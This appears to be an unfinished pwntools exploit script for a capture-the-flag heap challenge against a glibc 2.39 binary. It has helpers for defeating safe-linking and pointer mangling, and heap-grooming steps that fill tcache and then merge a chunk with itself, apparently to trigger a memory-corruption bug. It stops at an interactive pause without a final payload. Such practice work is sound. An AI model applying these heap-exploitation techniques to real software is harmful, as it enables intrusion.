#!/usr/bin/env python3

from pwn import *

exe = context.binary = ELF(args.EXE or '', checksec=True)
# libc = exe.libc
context.terminal = ['tmux', 'splitw', '-h']
context.encoding = 'utf-8'

gdbscript = '''
# tbreak main
dir ./glibc-2.39
# b *merge+205
continue
'''

pre_argv = []
post_argv = []

def get_conn(pre_argv=[], post_argv=[], gdbscript="", *a, **kw):
    host = args.HOST or ''
    port = int(args.PORT or 0)
    gdbscript = '\n'.join(line for line in gdbscript.splitlines() if line and not line.startswith('#'))
    exe_name = os.path.basename(exe.path)
    cmd = pre_argv + [exe.path] + post_argv

    if args.DOCKER:
        if args.REMOTE:
            p = remote(host, port, *a, **kw)
        else:
            p = process(f'docker run -i --rm {args.DOCKER}', shell=True)
        if args.GDB:
            sleep(1) # TODO: find better method
            gdb.attach(pidof(exe_name)[0], gdbscript=gdbscript, exe=exe.path, *a, **kw)
        return p
    if args.GDB:
        return gdb.debug(cmd, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote(host, port, *a, **kw)

    return process(cmd, *a, **kw)

io = get_conn(pre_argv, post_argv, gdbscript)
r = lambda *a, **k: io.recv(*a, **k)
rl = lambda *a, **k: io.recvline(*a, **k)
ru = lambda *a, **k: io.recvuntil(*a, **k)
cl = lambda *a, **k: io.clean(*a, **k)
s = lambda *a, **k: io.send(*a, **k)
sa = lambda *a, **k: io.sendafter(*a, **k)
sl = lambda *a, **k: io.sendline(*a, **k)
sla = lambda *a, **k: io.sendlineafter(*a, **k)
ia = lambda *a, **k: io.interactive(*a, **k)
rotate_left = lambda x, a, s=64: (x << a) | (x >> (s-a))
rotate_right = lambda x, a, s=64: (x >> a) | (x << (s-a))
safe_link = lambda addr, ptr: (addr >> 12) ^ ptr
ptr_mangle = lambda addr, cookie=0: rotate_left(addr ^ cookie, 17)
ptr_demangle = lambda addr, cookie=0: rotate_right(addr, 17) ^ cookie


alph = string.ascii_letters


def trace(func):
    def wrapper(*args, **kwargs):
        info(f"{func.__name__} {args} {kwargs}")
        return func(*args, **kwargs)
    return wrapper



@trace
def add(index, size, data=None):
    if data is None:
        data = alph[index] * size

    assert index <= 0x1f
    assert size < 255
    assert size > 0
    assert len(data) <= size

    sla("> ", f"1\n{index}\n{size}")
    sla("data: ", data)
    return index

@trace
def drop(index):
    assert index <= 0x1f
    sla("> ", f"2\n{index}")

@trace
def show(index):
    assert index <= 0x1f
    sla("> ", f"3\n{index}")

@trace
def showall():
    for i in range(0x1f):
        show(i)

@trace
def merge(dst, src):
    assert dst <= 0x1f
    assert src <= 0x1f

    sla("> ", f"4\n{dst}\n{src}")




# 7 chunks 0x210
for i in range(7):
    add(i, 0x100-2, alph[i] * (0x100-2))
    add(i+1, 0x100-2, alph[i+1] * (0x100-2))
    merge(i, i+1)


for i in range(8, 9):
    add(i, 0x100-2)
    add(i+1, 0xf0-2)
    add(i+2, 0x12-2)
    merge(i, i+1)
    merge(i, i+2)

p1 = 8

for i in range(7):
    drop(i)


add(0x1f, 0x10)
pause()

# drop(p1)
merge(p1, p1)

ia()
